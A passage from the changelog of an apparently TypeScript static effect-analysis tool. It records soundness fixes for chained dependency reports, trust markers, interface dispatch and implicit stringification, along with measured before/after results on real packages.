nothing goes silent — but **`deny Unknown[dispatch]` narrows**: it flips exit 1 → 0 on 4 of the 14 (conf,
got, ky, p-queue), in each of which every dispatch reason in the report was one of the malformed ones
(6/6, 56/56, 18/18, 10/10). A well-formed `dispatch:mod.Iface.member` is untouched and still fails the rule.

**A `.bind`-wrapped callback is no longer dropped when the callee's signature says nothing** (`scan.mjs`).
The `.bind` arm's position gate returned early on `!hofInvokesArg(…)`, a POSITIVE test whose value cannot
distinguish "the callee invokes this position" from "I have no evidence" — so an unresolved or loosely
typed higher-order callee meant SILENCE. Measured: a dependency's free-form `forEach(xs: any[], fn: any)`
dropped a `.bind`-wrapped local writer entirely and a scoped `deny Fs` went **exit 1 → exit 0**, with the
single-tree control unchanged in both arms. The arm now drops only on positive evidence of the opposite.
`any` cannot be that evidence — `xs.forEach(cb, thisArg?: any)` and a loose library's `fn: any` are the
same type with opposite meanings — so the callability probe went three-valued and the receiver slot is
recognised by parameter NAME. A/B over 22 real targets (~13,000 functions): zero gains, losses, Unknown
delta and entry delta, with the precondition instrumented to show the differing branch never fires there.

**The TRUST-MARKER INVARIANT is now asserted over every entry, before anything is written** (`scan.mjs`).
An entry whose `inferred` contains `Unknown` MUST carry `unresolved: true` (SPEC §2), and one naming a
DIRECT `Unknown` MUST carry a non-empty `unknownWhy` (⟨0.6⟩). Both are TIER-1 markers a consumer reads
INSTEAD of re-deriving the judgment, so a contradiction between them and the effect set is undetectable from
the outside — the consumer is told in one field that the set may be incomplete and in the next that it is
not. It is asserted rather than trusted because it has already shipped broken: `e66f29e` found a union entry
publishing `inferred: ['Unknown']` with `unresolved` ABSENT, live on all seven of rxjs's published unions.
Two independent producers derive the marker and a third would be easy to add. Fail-closed: a violation
writes NO report and exits 2, because a report whose trust markers lie is worse than no report. Verified to
CATCH (a mutated producer exits 2 and writes nothing) and measured silent on real output — 42 reports /
22 978 entries offline, plus 4 live chained consumer scans and 12 live producer scans with the union emitter
armed, zero violations.

⚠ **⟨0.19⟩ The reason class survives a dependency unit that only INHERITED its `Unknown`** (`scan.mjs`).
The half underneath `4dad22d`. ⟨0.6⟩ makes `unknownWhy` DIRECT-ONLY — required on a unit that introduces
`Unknown`, absent on one that merely inherited it — so a dependency's *exported* function publishes
`inferred: ['Unknown']` with no reason at all whenever the unresolvable call is one hop further in, and the
consumer falls back to `unresolved`. `4dad22d` fixed "the join drops the reason"; this is "the producer never
published one". Measured: `deny Unknown[reflect]` is exit 1 single-tree and **exit 0 chained**, at one hop and
at two, while the bare `deny Unknown` fires throughout — so only the class-targeted middle, which is how the
reason ratchet is actually adopted, reads green. The mirror is real too: the class DEGRADES to the catch-all,
so `deny Unknown[unresolved]` is 0 single-tree and 1 chained. (Found by the java sweep, which reached it
first.)

No format rung, no producer change, no §4 vocabulary change: the dependency's own `calls` edges already say
which of its units the `Unknown` came from, and that unit's `unknownWhy` is in the same report. Resolved at
LOAD time, **per report** (the keys are report-local `fn` quals, which collide freely between packages — the
cross-package key is the `hash`, and leaf-key joining across reports is the fabrication this vein exists to
avoid) and **at CLASS granularity**, one representative reason per class. Measured over 34 real dependency
reports / 22 328 entries: 9 206 entries carry `Unknown` with no reason and 9 122 (99.1%) have one recoverable,
but the raw strings blow up to 458 on a single core-js unit while the distinct CLASSES never exceed 3.

A/B over 4 chained real targets, both arms' engine files kept by content hash: **0 effect gains, 0 losses, 0
entry delta, 0 Unknown delta**; 57 functions gain a reason string, 17 lose one, and **every class lost is
`unresolved`** — the catch-all replaced by a real class (17 gains of `indirect`, 4 of `dispatch`). No function
lost its reason field. ⚠ a `deny E Unknown[<class>]` rule may newly fire on a chained consumer, and a rule
written against `unresolved` may stop firing where a real class is now known — both directions match the
single-tree control.

⚠ **⟨0.21⟩ A chained report that DECLARES ITSELF INCOMPLETE no longer grants coverage** (`scan.mjs`). SPEC
§2 rule 3 turns a report's silence into a purity claim; a report carrying a non-empty `unanalyzed` has just
said it never read some of its own source, so its silence about that source answers nothing. Measured
before the fix: a dependency with one unparseable file scans to exit 0 with a report that still names its
package, and a consumer calling a declaration that file was supposed to hold went from
`invisible: ["deplib"]` unchained — the honest hedge — to **absent from the report entirely**, a ⟨0.21⟩
positive purity claim about a function that writes to the filesystem, with `deny Fs` at exit 0. The
single-tree control over the same sources is exit 2 ("a gate cannot be green over unanalyzed code"), so
chaining an incomplete report was strictly WORSE than not chaining it: the dependency's own scan refused to
certify a gate over itself and the consumer certified one on its behalf. The same door `651c9f9` closed for
a report failing the §2.1 version check, with a different key.

The TREATMENT differs from staleness, and that difference is the point: a stale report's entries are
assertions from a build we do not trust and are downgraded to `Unknown`; an incomplete report's entries were
derived from source it DID read and are kept **unchanged**. Only the SILENCE hedges — strictly additive, no
effect is ever removed. Half 1's unanswerable-key `Unknown` still fires alongside the ledger hedge rather
than being replaced by it (letting the hedge replace it would have narrowed `deny E Unknown[dispatch]` — a
gate lost to a fix), and an `import` backed only by an incomplete report discloses
`Unknown[incomplete-dep:<pkg>]`, the initializer-edge half of the same argument. ⚠ a chained consumer may
newly carry `invisible`/`Unknown` where a dependency's report is incomplete; regenerate baselines.

⚠ **⟨0.20⟩ A chained dependency's masked Net surface no longer arrives certified** (`scan.mjs`). `hosts` is
a LOWER bound and `netClass`'s `unknown-host` is the producer's published judgment that it is one; the join
copied the literals and not the judgment. A dep entry reading `netClass: ['known-telemetry','unknown-host']`
arrived at the consumer as `['known-telemetry']`, and `deny Net[unknown-host]` — a rule whose entire job is
to catch a destination candor cannot see — went exit 1 → exit 0 one package boundary along, against a
single-tree control that is exit 1 in both arms. The same hole let a literal host in the CONSUMER's own body
certify a chained dep's hostless Net (candor-java `e24edd9`'s masking shape, one boundary along). A
fail-closed marker failing open at the boundary, the sibling of `e66f29e`; no format rung, since the
dependency already published the answer under the hash the consumer joins. ⚠ `deny Net[unknown-host]` may
newly fire on a chained consumer.

⚠ **⟨0.19⟩ A chained dependency's Unknown keeps its REASON CLASS at the consumer** (`scan.mjs`). The dep
join copied `inferred` and `invisible` only, so a dependency's `Unknown[reflect:eval]` arrived as a bare
`Unknown` and fell back to the generic `unresolved` — and `deny Net Unknown[reflect]`, a rule written to
bite exactly that hole, stopped biting one package boundary away. The ts sibling of candor-java `6ab26e4`,
and the root cause was the same **duplication**: the CallExpression arm and the desugared-declaration arm
each spelled the apply-a-dep-entry copy out, drifted, and the reason class was added to neither. There is
one `applyDepHit` now. A report failing the §2.1 version check keeps the bare `Unknown`: its reasons are
assertions from a build we do not trust, and `unresolved` is the honest class for "we cannot say why".

Measured, chained over four `@ukri-tfs` services against five workspace packages: **0 effect gains, 0
losses, entry counts identical, and 606 functions gain a real reason class** where they read `unresolved`
(`callback:value.trim` ×570, `dispatch:…` the rest). Producer reports byte-identical — this is
consumer-side only. ⚠ a narrowed `deny E Unknown[<class>]` rule may newly fire on a chained consumer; that
is the rule finally seeing what it was written for. Five tests, the second fixture (a rule naming a
*different* class must still pass, so "the class travels" has not become "every narrowed rule matches")
written to pin the direction; both guards mutated out with their named failing tests.

⚠ **A union entry carrying `Unknown` now carries the trust marker too** (`scan.mjs`). `unresolved` was set
on the `broad` arm only, so an `interfaceUnion` entry that *inherited* `Unknown` from an implementer's body
published `inferred: ['Unknown']` with `unresolved` absent — telling a machine consumer in one field that
the set may be incomplete (SPEC §2: "true if `inferred` may be incomplete") and in the next that it is not.
Live on real code: every one of the seven unions `rxjs` published had it. The marker now follows the set,
exactly as it does for an ordinary entry; the *reason* stays scoped to `broad`, correctly, since ⟨0.6⟩
requires `unknownWhy` on a **direct** `Unknown` source and an inherited one is not that. Found while tracing
the entries a truncated census drops.

⚠ **A real entry claiming a union's hash no longer suppresses the union** (`scan.mjs`). The interface-CHA
emitter skipped any hash already published by a real entry, where candor-java **merges** it (`48a5f18`).
That commit's argument transfers whole: publishing under a hash is answering *what can running this member
do*, so `['Fs']` under a hash a consumer keys on is a purity claim about everything else the dispatch
reaches. TypeScript reaches the collision by a **bare name** — the hash is `pkg#Store.save`, so any
`class Store` in the package claims the key an interface-typed consumer forms, whether through declaration
merging (`interface Store` + `class Store` are one name) or through two unrelated declarations sharing a
name across files. Measured on the second shape: in-scan, `go(s: Store) { s.save() }` reads `['Fs','Net']`
and `deny Net` exits 1; split and chained, the consumer read the unrelated class's `['Env']` — a dropped
`Fs` *and* `Net` with `deny Net` at exit 0, plus a fabricated `deny Env` catch. The engine contradicting
itself across the scan boundary.

**Where this departs from java, and why it is not `mergeUnionInto`.** java widens the claiming entry in
place; it can, because there the claimant is the interface's own `default` **method**, a body whose in-scan
dispatch site is already charged the whole CHA union. TypeScript interfaces have no bodies, so the claimant
is always a **class** body — and widening it charges that class with effects a *different* class performs.
Measured with java's merge ported literally: `src.other.Store.save`, whose body only reads an environment
variable, comes back `['Env','Fs','Net']` and the producer's own `deny Net` names it as a violator. That is
precisely the hazard java's own comment names when it refuses to widen `declared`/`overdeclared`, one field
along. So the union is emitted as its **own** marked entry under the shared hash and SPEC §2's documented
duplicate-hash **UNION** rule does the join at the consumer: the same answer java's merge produces, with no
analysed unit's assertions rewritten and no `analyzed` arithmetic disturbed. java's "return `real`
unchanged when the union adds nothing" survives as a dedup, so reports stay byte-identical wherever there
is nothing to add; a `broad` union always publishes, because its `unresolved`/`unknownWhy` is a disclosure
about the *dispatch* that a resolved class entry does not make.

⚠ **A truncated typings census refuses to PUBLISH, not to look** (`scan.mjs`). The published-typings walk
gives up past 128 declaration files, and it discarded the typings arm when it did — landing the refusal on
the *evidence* side, when the evidence is the only thing that can tell the engine an interface name means
two different things. The comment beside the cap argued over-matching is safe because "an extra declaration
can only make a name ambiguous (refused)": true of the files the walk collects, false of the arm it throws
away whole. For a package whose `.d.ts` tree is big enough, the ambiguity counter read 1 instead of 2, the
never-guess guard did not fire, and the package published its **internal** `Store` (implementer does `Net`)
as the answer for the **public** one (implementer writes to disk) — `pkg#Store.save -> ['Net']` with
`unresolved: false`. A consumer then inherited a fabricated `Net` (`deny Net` catching a dispatch that
cannot reach the network) and a dropped `Fs` (`deny Fs` green at exit 0 on one that does): the exact defect
`d7060ca` measured and closed, restored for precisely the packages big enough to hit the cap.

Now a truncated census makes **every** name refuse, routed through the never-guess guard the emitter already
has — two declarations of a name, and a census that cannot prove there is only one, are the same evidential
position. Half 1's unanswerable-key arm is the floor under it at the consumer, so refusing costs disclosure
rather than honesty. A census that *completes*, however large, publishes exactly what it did before.

Measured. The cap bites **3 packages in 3 213** across eight real `node_modules` trees (88 of them declare a
wildcard typings pattern at all): `rxjs` twice and `@angular/common`. `@angular/common` published no unions
either way; `rxjs` loses **7, every one of them a bare `['Unknown']`** — no concrete effect is lost anywhere,
and a consumer dispatching on `rxjs.Observer.next` comes out *better*, `Unknown[dispatch:rxjs.Observer.next]`
where it previously read `Unknown[unresolved]` (the union's reason class does not survive the dep join —
still open). Seventeen other published packages and seven workspace producers carrying 13 union entries:
**byte-identical**. Six regression tests, the second fixture (a big-but-complete census must still publish)
written first, and the guard mutated out with its four named failing tests recorded.

**Build id moved to 0.23.2, and an untrusted chained report no longer licenses silence** (`scan.mjs`,
`package.json`). The per-file module unit key landed without a version bump, so a build with the *new* key
shape and a build with the *old* one both called themselves `candor-ts-0.23.1` and §2.1 could not tell them
apart. Two separate things follow, and only the second is a code fix:

- The **build id must move with any wire-visible key change**, because §2.1 staleness is the only thing that
  reads it. Not moving it disarms every protection that *does* work — ordinary call joins stop downgrading
  to `Unknown`, and the AS-EFF-005 baseline guard stops invalidating.
- It would **not** have closed the hole it looked like it closed, and the code comment claiming it did is
  corrected rather than trusted. Staleness rewrites the *content* of the keys a report carries; it can never
  conjure a key the report lacks, so an already-installed consumer whose only lookup is `<pkg>#<module>`
  misses whatever the version says. Measured with the pre-change build as the consumer over a report from
  this one: the importer is **absent from `functions`** — a ⟨0.21⟩ purity claim — and `deny Fs` sits at exit
  0, where the single-tree control is exit 1 in both arms. Nothing a new report can carry fixes that either:
  the old consumer's code is frozen and reads exactly one discriminator.

What *is* fixable is the same hole in this build, for the next key change. ⚠ **A chained report that fails
the §2.1 version check now grants no coverage.** Previously it was registered as covering its package
anyway, so the keys it carried read `Unknown` (right) while every key it simply did not contain read **pure**
(wrong, and silent) — a purity claim on the authority of a report the engine had just decided not to trust.
Now an unanswered key falls back to the κ ledger's `invisible: [pkg]` hedge, and an `import` backed only by
such a report discloses `Unknown` with `stale-dep:<pkg>` instead of nothing. Fires only on a version
mismatch — a configuration the family already treats as invalid gate input.

Also: `depInitCell` tries the **precise** per-file key before the legacy `<pkg>#<module>` one. The legacy
branch ran first and won unconditionally, so a report carrying both shapes was answered by the union the
per-file key exists to replace.

Measured. Nine real chained reports across five `@ukri-tfs` packages and four services, 2 587 entries, both
arms' engines kept by content hash: **byte-identical** once the version string is normalised — the predicted
result, since none of those runs has a version mismatch. The mechanism was then shown live on the same
corpus rather than assumed reachable (standing bar item 8): with one dependency report marked as another
build, `invite-service` gains **76 `invisible` hedges and 10 functions that were absent from the report
entirely**, with 0 effect losses. Eight regression tests, each guard mutated out and its named failing test
recorded.

⚠ **A chained lookup that could never have been answered no longer reads as a purity claim** (`scan.mjs`).
candor-spec `DEP-RECEIVER-TYPING-DESIGN.md`, half 1; conformance PART 21 now runs the ts arm alongside
java and rust. When a call into a chained dependency finds no entry, that means one of two things, and the
engine drew no distinction between them:

- **keyed-and-missed** — the key names a body the dependency scanned (`declare class C { m() }`,
  `declare function f()`). Dependency reports omit pure functions (SPEC §2 rule 3), so absence IS the
  dependency's answer. Unchanged: silence stays silence.
- **no answerable key** — resolution landed on an *abstraction*: an interface method or property
  signature, an anonymous type-literal member, an `abstract` member. No body is hashed under that name in
  the dependency, whatever its implementations do, so the lookup was never a question. Now `Unknown` with
  `dispatch:<pkg>.<Owner>.<member>`; previously the caller was **absent from the report entirely**, which
  under the ⟨0.21⟩ manifest is a positive purity claim rather than a gap.

TypeScript arrives at this by a different road than rust, and the canonical fixture from the design note
does **not** reproduce here: return types travel in the `.d.ts`, so a factory-bound receiver is typed and
`build().fetch()` joins precisely. A receiver TS genuinely cannot type is `any`, which already read
`callback:` Unknown. What was silent is the receiver typed to an abstraction the dependency's report has
no vocabulary for — `build(): Fetcher` over a `.d.ts` whose only body is hashed `pkg#Client.fetch`.

The trigger is a **conjunction of three**, not "untyped receiver" (which is pervasive, and hedging on it
would be the false-uncertainty failure): the key is unanswerable, the value comes from a package, **and
the package is CHAINED**. The third is load-bearing — for an unchained package the κ ledger already
discloses `invisible: [pkg]`, so a second voice would be noise; it is precisely when the package is
covered that the ledger correctly falls silent and that silence becomes the confident claim.

Measured. Unchained, 10 real targets (candor-ts, 5 ukri-tfs packages, 4 services): **0 gains, 0 losses,
entry counts identical** — the third conjunct holding on real code. Chained (`--workspace`) over 5
ukri-tfs services: **5 gains, 0 losses** across ~1000 analysed functions. Chaining the same dependency
reports *without* producer-side `interfaceUnion` entries (the plain `CANDOR_DEPS` shape): 8 gains on 202
analysed functions, and 3 on 453. Every gain traced — `@ukri-tfs/message-handling#OutboundChannel.publishRaw`
(implementations publish to SNS; that package declares the interface name twice, so the union's
never-guess ambiguity guard correctly declines and this arm is the fail-closed floor underneath it),
`@ukri-tfs/common#CoreLogger.info`/`.error` (implementations reach `Clock`), `ServiceHostNames.getUrl`
(reaches `Env`), and `FastifyInstanceDecorations.getServices` (installed at runtime by
`fastify.decorate('getServices', …)` — genuinely unresolvable). ⚠ may add `Unknown` to functions
previously reported pure when a dependency report is chained.

⚠ **Four mechanisms that died at the SCAN BOUNDARY** (`scan.mjs`). Take code candor analyses soundly,
split it across a package boundary, scan the dependency separately and chain its report — the arrangement
candor's own docs recommend — and the effect disappeared. The dependency's report held the right answer
under the right key and nothing looked for it. Recorded four-way in candor-spec
`SOUNDNESS-VEIN-crossing-the-scan-boundary.md`; this closes the four ts mechanisms. Three of them were
**gate-level, not report-level** — `deny Fs` went exit 1 (correct) → exit 0 (a false all-clear) on
identical source, and is back to exit 1.

- **Implicit coercion into a dependency.** `` `${e}` `` / `String(e)` / `JSON.stringify(e)` / `arr.join()`
  where `e`'s `toString`/`toJSON` lives in a chained dep emitted *nothing* — no effect, no `Unknown`, no
  `invisible`. `coercionTargets` collected LOCAL members only, and the design note there argued the κ
  ledger covered the rest; measured, it does not, because a coercion is not a CallExpression and the
  ledger lives in the CallExpression handler.
- **`new DepClass()`.** Every scan mints a `Class.constructor` unit (field initializers run at
  construction), so the dep's report carries `<pkg>#<Class>.constructor` — but the join keys on
  `decl.name`, and a constructor declaration has none, so the lookup was skipped; the implicit-ctor arm
  never consulted the chain at all.
- **A dep function passed BY REFERENCE to an invoking HOF** (`xs.forEach(depWrite)`,
  `setTimeout(depWrite, 0)`). Neither an edge nor an `Unknown`: the opaque-callback guard excluded it
  because "dep calls flow through the κ/invisible channel" — a channel a by-reference pass never enters.
- **The MONOREPO shape.** A symlinked workspace dep produced **no disclosure at all** — no `invisible`,
  no `coverage.uncovered`, no stderr advisory — because every disclosure arm was gated on a
  `node_modules/` path segment, which a symlink's REAL path does not have. The published-package shape of
  the same code disclosed correctly, so in a monorepo every cross-package reach read confidently pure
  until someone remembered `--workspace`. Pure disclosure fix; no effect attributed, no verdict moved.

Following the rust template (`candor-rust 1623a07`), none of these adds a resolution path: each routes
its declaration through the decision procedure the call path already runs — chained sibling report (SPEC
§2 `hash` join), then the §5.1 manifest, then the κ-coverage ledger.

No fabrication. A/B over 13 real targets (candor-ts, 8 published npm packages, 4 ukri-tfs monorepo
packages/services), unchained: **0 effect gains, 0 effect losses**, 166 `invisible` gains (all in the
three monorepo targets, each naming a real symlinked sibling). CHAINED (`--workspace`) over 4 ukri-tfs
services: **7 effect gains, 0 losses**, every one traced to
`@ukri-tfs/common#ServiceHostNamesFromAwsServiceDiscovery.constructor → ['Clock','Env']` reaching
`createServiceHostNamesForDsApi`. The coercion arm is entered a few hundred times across the corpus and
correctly contributes nothing every time (ES-lib / `@types/node` terminals) — the anti-flood property
holding under load rather than an unexercised path. ⚠ may add effects/`invisible` to functions previously
reported pure when a dependency report is chained.

⚠ **Implicit STRINGIFICATION reached through dispatch or a formatting sink is no longer read silently
pure** (`scan.mjs`, the coercion-desugaring arm). Closes the four-way common-mode vein recorded in
candor-spec `SOUNDNESS-VEIN-implicit-stringify.md` — found on HikariCP by the dynamic syscall oracle
(`ConcurrentBag.remove` inferred `[Log]`, observed `[Clock]`) and reproduced in all four engines.

The engine already desugared the JS coercion protocol (`` `${x}` `` / `"s" + x` / `String(x)` /
`JSON.stringify(x)` → the operand's `toString`/`valueOf`/`toJSON`/`[Symbol.toPrimitive]`), but resolved
the member on the operand's **declared** type only. Two shapes stayed silent:

- **Dispatch.** An INTERFACE- or BASE-CLASS-typed operand whose type declares no `toString` resolved to
  the pure lib.es `Object.prototype.toString` and edged nowhere — even when the only local implementor's
  `toString` performs I/O. Now CHA-dispatched over the type's local implementors/subclasses, reusing the
  `interfaceImpls` index ordinary dispatch already uses plus a new `classDescendants` sibling of
  `classOverrides`. No `Unknown` fallback and no ≤12 family bound are needed here (unlike ordinary
  dispatch): the coercion protocol has a **known-pure terminal**, so "no local member" is a genuine pure
  resolution rather than a dropped target — which is what keeps this from turning every template literal
  in every program into an `Unknown`.
- **Sinks.** The stringification happening INSIDE a library, with no coercion node at the call site:
  `console.*` with an object argument, a logging level-method on an external logger
  (`logger.warn("%s", e)` — the direct analogue of the SLF4J parameterized call the vein was found on),
  and `Array.prototype.join`/`toString` plus array elements under
  `` `${arr}` ``/`String(arr)`/`JSON.stringify(arr)`, which coerce every element.

No fabrication: the mechanism edges only where the operand's type genuinely declares a LOCAL
`toString`/`valueOf`/`toJSON`, so string/number/plain-object/library-typed operands contribute nothing.
A/B over ~17,000 analyzed functions in 8 real repos (ukri-tfs 9,178 · nest · typeorm · zod · graphql-js ·
ts-node · winston · pino): **0 changed effect sets, 1 new call-graph edge**
(`printSchema.printUnion → GraphQLObjectType.toString`, a genuine `types.join(' | ')` over an object
array; the target is pure, so no effect moved). Scan time unchanged.

Residual, disclosed: `JSON.stringify` is not recursed through named object PROPERTIES
(`JSON.stringify({ wrapped: e })` does not reach `e.toJSON`) — only array elements. Recursing arbitrary
object graphs is where flood risk lives, so the precise subset shipped instead.

## [0.23.1] — 2026-07-20

**Performance — the pass-3 least-fixpoint is no longer O(V²) on deep call graphs (no output change).**
Both fixpoint sweeps (effects + the literal surfaces) used `while (changed) { for [,rec] of fns }`, which
re-swept every function on every pass, so the pass count equalled the longest back-to-front call chain —
O(V²) on deep whole-project graphs (a 6000-deep chain took ~8.9s). Replaced with a worklist over a shared
callee→callers reverse index: a function is reprocessed only when a callee actually gained an effect. Same
monotone set-union (confluent) least fixpoint → order-independent → **report byte-for-byte identical**
(verified via `--json` across a 6000-deep chain (1.6 MB report) and a depth-30 layered project; `npm test`
green). ~1.4× on the deep chain, ~1.05× on realistic-depth projects; trivial graphs unaffected. Mirrors the
worklist fix in the Java engine (both are whole-project analyzers).

⚠ **Sync callback-invoker: an OPAQUE callback handed to a synchronous HOF (`forEach`/`map`/`filter`/`some`/
`every`/`find`/`flatMap`/`reduce`/…) is no longer read silently pure** (`scan.mjs`, the `HOF_INVOKERS` arm).
`arr.forEach(cb)` where `cb` is a parameter (or any callable the checker can't resolve to a body) is INVOKED
by the HOF — but the es-lib signature resolved the CALLEE, so the callback reference was dropped ⇒ the function
read PURE though it runs caller-supplied code (the cardinal sin; the direct `cb()` form was already `Unknown`).
It now discloses `Unknown` (`callback:<cb>`), matching the direct-call posture. This is the **TS arm of a four-way
sync-callback-invoker parity fix** (candor-java shipped it as `c755acd`, `Rules.SYNC_CALLBACK_INVOKERS`).
**OPAQUE-ONLY guards** keep over-disclosure at the floor — an INLINE arrow (`arr.forEach(x => …)`, the
overwhelming majority) keeps its lexically-analyzed effect; a RESOLVABLE named/local callback keeps its resolved
effect; a PURE global builtin (`.filter(Boolean)`, `.map(String)`) stays pure; and only the callback POSITION
(arg 0) is considered, so `reduce(cb, initialValue)`'s seed is never mistaken for the callback. A/B on real code
(fp-ts) added `Unknown` to 10 genuine opaque-callback sites with **zero** concrete-effect fabrication and **zero**
lost effects; zod/p-map/ky/p-queue showed zero delta (all inline-arrow / pure-global). ⚠ may add `Unknown` to a
function previously reported pure.

## [0.23.0] — 2026-07-20

Spec floor → **0.23**. Soundness-increasing, report-shape-neutral:
- **cross-package interface dispatch** (interfaceUnion, the 0.23 rung): a chained consumer's interface
  method resolves to the impl's effect across packages (gated behind `CANDOR_WORKSPACE_CHAIN`). PART 18.
- **⚠ opaque callback → synchronous invoker** (`arr.forEach(cb)`/`map`/`filter`/… with an opaque callback
  the checker cannot pin to a body) discloses `Unknown` — the four-way sync-callback rung (PART 1
  `sync_callback_opaque`). Inline arrows and resolvable callbacks keep their analyzed effect (no flood).

## [0.22.0] — 2026-07-18

Spec floor → **0.22** (the `verify` oracle rung; report/verdict schema unchanged from 0.21). candor-ts folds in
the **effect-polymorphism fix** (`scan.mjs` pass 2c): `process.env` aliased through a parameter into a helper that
writes it — e.g. dotenv's `populate(processEnv){ processEnv[k]=v }`, called by `config` with
`let processEnv = process.env` — is no longer read silently pure. Reconciled along the callgraph: a **must**-alias
argument into a written parameter yields `Env`; a reassignable **may**-alias yields `Unknown` (disclosed, never
fabricated). Scoped to `process.env`; a corpus census showed the two conditions coincide on ~1 leaf per 806
functions, so the benign argument-mutating majority is untouched. Found on the public corpus (dotenv). ⚠ may add
`Env`/`Unknown` to a function previously reported pure.

⚠ **`candor verify` now attributes effects TRANSITIVELY — the oracle falsifies candor's core (transitive) claim,
not only leaf classifications.** candor's report is transitive (a function that *reaches* an effect is effectful),
but the runtime capture (`verify-emit.mjs`) attributed each observed effect only to the **nearest** project frame
(the leaf). It was therefore structurally blind to a transitive cardinal sin: a CALLER that reaches an effect
through a dropped/dynamic edge and is reported `pure` was never tested (the effect landed on the leaf; the caller's
observed set was empty ⇒ H held vacuously). `emit` now records the effect at **every** project frame on the stack
(`projectSites()`), and the downstream span-attribution (`verify-core` `attribute`) maps each frame's call-site line
to the function enclosing it — so a caller-level miss is caught (`t.middle: ran {Fs} declared {pure}`). A distinct
`(site,effect)` is written once (global set), bounding the trace. This brings the Node arm to the candor-java
`-javaagent` oracle's transitive attribution. Regression-gated by three new `verify:` transitive checks in `test.mjs`
(report-is-transitive, caller-chain-witnessed-holds, transitive-caller-miss-violates). Verify-only; report/verdict
bytes unchanged.

## [0.19.0] — 2026-07-17

Reason-scoped `Unknown` policies (SPEC §6.2): `deny E Unknown[reflect,dispatch,indirect,native,unresolved,setup]`
narrows the `Unknown` part of a deny to a fixed reason-class vocabulary, with the `dynamic`/`*` aliases and
config `.candor/config` `unknown-alias <name> = <class…>` names. Bare `deny E Unknown` is unchanged
(`Unknown[*]`); an unrecognized reason maps to `unresolved`; the class propagates transitively. An AS-EFF-006
`--gate-json` verdict whose `effects` include `Unknown` carries a **`reasonClass`** array. Report bytes
unchanged. Also: the **SETUP diagnostic** — a call into a declared-but-uninstalled npm dependency is tagged
`no-node_modules:<pkg>` (reason class `setup`), and a scan-time line names the `npm install` fix; because
`Unknown[dynamic]` excludes `setup`, a strict gate bites genuine dynamism while tolerating the fixable holes.

## [0.18.0] — 2026-07-16

### spec 0.18 — the trust-trio

candor-ts now declares **spec `0.18`** (`SPEC_VERSION` in `scan.mjs` + `query.mjs`). A pinned-tool-surface
rung (no report/verdict change), closing three ways the tool could quietly mislead — all pinned four-way:

- **`--strict` advisory-verb CI gate**: `fix-gate`, `gains`, `unverified` are advisory (exit 0); `--strict`
  makes each a CI gate (exit 1 while a finding remains). `gains` rejects a swallowed `--policy` (exit 2),
  naming the scan-time `deny <E> gained` gate (`AS-EFF-005`).
- **mostly-Unknown disclosure**: the scan opener + `tour` never say "nothing hidden" over a ≥⅓-Unknown graph;
  `tour --json` carries an additive `unknown: {count, total}`.
- Hardening from a Fable-model code review (the earlier round already rejected single-dash typos + tolerated
  `--text` via the shared grammar).

## [0.16.0] — 2026-07-16

### spec 0.17 — the callgraph-aware baseline guard, with an Unknown-only advisory

candor-ts now declares **spec `0.16`** (`SPEC_VERSION` in `scan.mjs` + `query.mjs`; the report
envelope + `--gate-json` verdict carry it). A consumer pinning `spec == "0.15"` must accept `0.16`.
Report bytes for a covered project are otherwise unchanged; the change is in the baseline ratchet, not
the analysis.

### ✨ Callgraph-aware baseline guard ⟨0.16⟩ — pure→effectful is caught

The AS-EFF-005 baseline ratchet in `scan.mjs` now keys function *existence* on the baseline
`.callgraph.json` sidecar (the same node-set `origin` uses), not on the report's effect table — which
OMITS pure functions. A function that was pure in the baseline and is now effectful is therefore a
genuine gain and fires the ratchet (exit 1), where before it slipped through as "not in the baseline".
The sidecar loader is a stricter inlined one than `gains`' tolerant reader: an absent sidecar
degrades to report-only with a note; a **corrupt** sidecar exits 2, so a broken sidecar can never
silently narrow the guard.

### Unknown-only gains are advisory, not a regression

Corpus testing on real dependency bumps showed the guard firing on gained `Unknown` alone —
resolution noise, not a capability gain. `Unknown` is the §4 trust marker (pure policies exclude it),
so failing CI on a pure→Unknown transition breaks innocuous bumps. Now the ratchet (exit 1) fires
only on gaining a **real** boundary effect; an `Unknown`-only gain is disclosed as one advisory note
with the exit unchanged. A real+Unknown gain still fails, and the shown effects are the real set with
`Unknown` filtered out. Pinned by conformance PART 15b/15c.

## [0.15.0] — 2026-07-15

### spec 0.15 — the coverage envelope, plus host-resolution and Env recall

candor-ts now declares **spec `0.15`** (`SPEC_VERSION` in `scan.mjs` + `query.mjs`; the envelope +
`--gate-json` verdict carry it). **⚠ report bytes change** — a consumer pinning `spec == "0.14"` must
accept `0.15`; a report over a project with uncovered dependencies gains the `coverage` envelope
field, and code reaching a const-anchored / literal-head host or an indirect `process.env` read gains
effects (`Llm`/`Db`/`Env`) it did not carry at 0.14 (regenerate baselines). A fully-covered report
stays **byte-identical** to a 0.14 one, so the rung is wire-compatible for covered projects.

### ✨ The coverage envelope ⟨0.15⟩ — the κ ledger travels with the report

What the scan could **not** see is now disclosed *in* the report, not only on stderr: the new §2
`coverage` envelope field carries the uncovered-dependency ledger (omitted when empty — a covered
report is byte-identical). The `--gate-json` verdict gains a **verdict-preserving** `coverage`
advisory (key order pinned `[spec, ok, violations, coverage]` — it informs, never flips `ok`), and
`gains` (the CLI verb and the MCP `candor_gains` tool, via one shared code path) re-discloses the
current ledger plus a `coverageDelta` — `{ nowUncovered, noLongerUncovered }`, names-only — so a
version-pair comparison says what went dark and what came back. Both pre-existing per-function
postures are untouched: resolvable-but-uncovered stays invisible, unresolvable stays `Unknown`.
Pinned by conformance PART 4s.

### Host-resolution recall — const-string and literal-head hosts now refine

Two common URL shapes that read as bare `Net` now resolve their host and fire the §1 `Llm`/`Db`/`Net`
refinement exactly like an inline literal:

- **Const-string resolution** (PART 4q): `const API_BASE = "https://api.openai.com/v1";`
  `` fetch(`${API_BASE}/x`) `` — a const-anchored ref, template head, or const-left concat resolves via
  the checker only when the symbol's *every* declaration is a const string literal.
- **Literal-head extraction** (PART 4r): `` fetch(`https://api.openai.com/v1/${p}`) `` — a template or
  concat whose literal head completes the authority, with interpolation only in the path, extracts
  the host.

The boundaries are sound, no fabrication: a split authority, whole-host interpolation, interpolated
port, `let`/`var`, or runtime value stays bare `Net`; a literal-head non-model CDN stays `Net`.

### Env recall fix — indirect `process.env` reads no longer read silent-pure

`Env` was classified only for a direct `process.env.KEY` dot access; bracket access
(`process.env["K"]`), a local const-alias (`const env = process.env; env.K`), destructuring
(`const { K } = process.env`), and the `in` operator (`"K" in process.env`) all read **silent-pure**
— a silent `Env` under-report on common config idioms, found via **real-world corpus testing**
(chalk / supports-color, which reported 0 `Env`). Symbol-based alias tracking (cleared on
